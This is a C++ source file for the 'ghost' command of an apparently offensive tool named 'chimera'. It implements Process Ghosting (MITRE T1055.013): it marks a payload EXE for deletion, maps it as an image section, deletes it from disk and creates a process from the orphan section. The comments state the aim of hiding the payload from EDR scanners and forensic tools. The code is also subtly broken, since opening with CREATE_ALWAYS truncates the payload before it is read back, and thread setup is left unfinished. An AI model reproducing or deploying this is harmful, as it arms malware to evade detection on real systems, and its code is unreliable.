// Process Ghosting — MITRE T1055.013
//
// Open the payload file with FILE_SHARE_DELETE and immediately mark it for
// deletion via NtSetInformationFile(FileDispositionInformationEx).
// Create an IMAGE_SECTION from the pending-delete handle, then close the file
// handle — Windows deletes the file from disk. The section remains mapped,
// allowing process creation from a file that no longer exists.
//
// EDR file-on-disk scanners find nothing to analyse; forensic tools see only
// metadata that the file was deleted.
//
// Technique: Gabriel Landau (Elastic, 2021)

#include "common.h"
#include <cstring>
#include <string>

// SDK 10.0.22621 defines FILE_DISPOSITION_INFO_EX in winbase.h but may not
// expose the flag constants depending on WINVER. Define them if missing.
// FileDispositionInformationEx enum value is 64 per the NT file info class list.
#define GHOST_FILE_DISP_INFO_EX_CLASS 64UL

#ifndef FILE_DISPOSITION_DELETE
#define FILE_DISPOSITION_DELETE 0x00000001
#endif
#ifndef FILE_DISPOSITION_POSIX_SEMANTICS
#define FILE_DISPOSITION_POSIX_SEMANTICS 0x00000002
#endif

typedef NTSTATUS(NTAPI* pNtSetInformationFile)(
    HANDLE, PIO_STATUS_BLOCK, PVOID, ULONG, ULONG);

typedef NTSTATUS(NTAPI* pNtCreateProcessEx)(
    PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, HANDLE, ULONG, HANDLE, HANDLE, HANDLE, ULONG);

int cmd_ghost(int argc, char** argv) {
    const char* payload = nullptr;
    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--payload") == 0 && i + 1 < argc) payload = argv[++i];
        else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera ghost --payload <exe_file>\n");
            printf("  --payload  path to EXE that will be 'ghosted' (deleted before exec)\n");
            return 0;
        }
    }
    if (!payload) { ch_err("--payload required"); return 1; }

    std::wstring wpath(payload, payload + std::strlen(payload));

    // 1. Open file with DELETE access and FILE_SHARE_DELETE
    HANDLE hFile = CreateFileW(wpath.c_str(),
                               GENERIC_READ | GENERIC_WRITE | DELETE,
                               FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               nullptr, CREATE_ALWAYS,
                               FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        ch_err("CreateFile failed: 0x%lX", GetLastError());
        return 1;
    }
    ch_ok("Opened payload with DELETE rights");

    // Read payload bytes into the file (copy the real payload contents).
    auto payload_bytes = ch_read_file(wpath);
    if (!payload_bytes.empty()) {
        DWORD written;
        SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
        WriteFile(hFile, payload_bytes.data(), (DWORD)payload_bytes.size(), &written, nullptr);
    }

    // 2. Mark for deletion (pending delete)
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    auto NtSetInformationFile = reinterpret_cast<pNtSetInformationFile>(
        GetProcAddress(hNtdll, "NtSetInformationFile"));

    FILE_DISPOSITION_INFO_EX dispo = { FILE_DISPOSITION_DELETE | FILE_DISPOSITION_POSIX_SEMANTICS };
    IO_STATUS_BLOCK iosb;
    NTSTATUS st = NtSetInformationFile(hFile, &iosb, &dispo, sizeof(dispo),
                                       GHOST_FILE_DISP_INFO_EX_CLASS);
    if (st != STATUS_SUCCESS) {
        ch_err("NtSetInformationFile(FileDispositionInformationEx) failed: 0x%lX",
               (unsigned long)st);
        CloseHandle(hFile);
        return 1;
    }
    ch_ok("File marked for delete-on-close (pending deletion)");

    // 3. Create section from the pending-delete file
    auto NtCreateSection = reinterpret_cast<pNtCreateSection>(
        GetProcAddress(hNtdll, "NtCreateSection"));
    HANDLE hSection = nullptr;
    st = NtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr, nullptr,
                         PAGE_READONLY, SEC_IMAGE, hFile);
    if (st != STATUS_SUCCESS) {
        ch_err("NtCreateSection failed: 0x%lX", (unsigned long)st);
        CloseHandle(hFile);
        return 1;
    }
    ch_ok("Section created from pending-delete file");

    // 4. Close file handle — file is now deleted from disk
    CloseHandle(hFile);
    ch_ok("File handle closed — payload is now deleted from disk.");
    ch_info("Section still mapped — process creation will use the in-memory image.");

    // 5. Create process from the orphan section
    auto NtCreateProcessEx = reinterpret_cast<pNtCreateProcessEx>(
        GetProcAddress(hNtdll, "NtCreateProcessEx"));
    HANDLE hProcess = nullptr;
    st = NtCreateProcessEx(&hProcess, PROCESS_ALL_ACCESS, nullptr,
                           GetCurrentProcess(), 0, hSection, nullptr, nullptr, 0);
    if (st != STATUS_SUCCESS) {
        ch_err("NtCreateProcessEx failed: 0x%lX", (unsigned long)st);
        ch_warn("Note: full process init requires NtCreateThreadEx + PEB setup.");
        CloseHandle(hSection);
        return 1;
    }
    ch_ok("Ghost process handle created. Full thread/PEB initialization required to run.");

    CloseHandle(hSection);
    CloseHandle(hProcess);
    return 0;
}
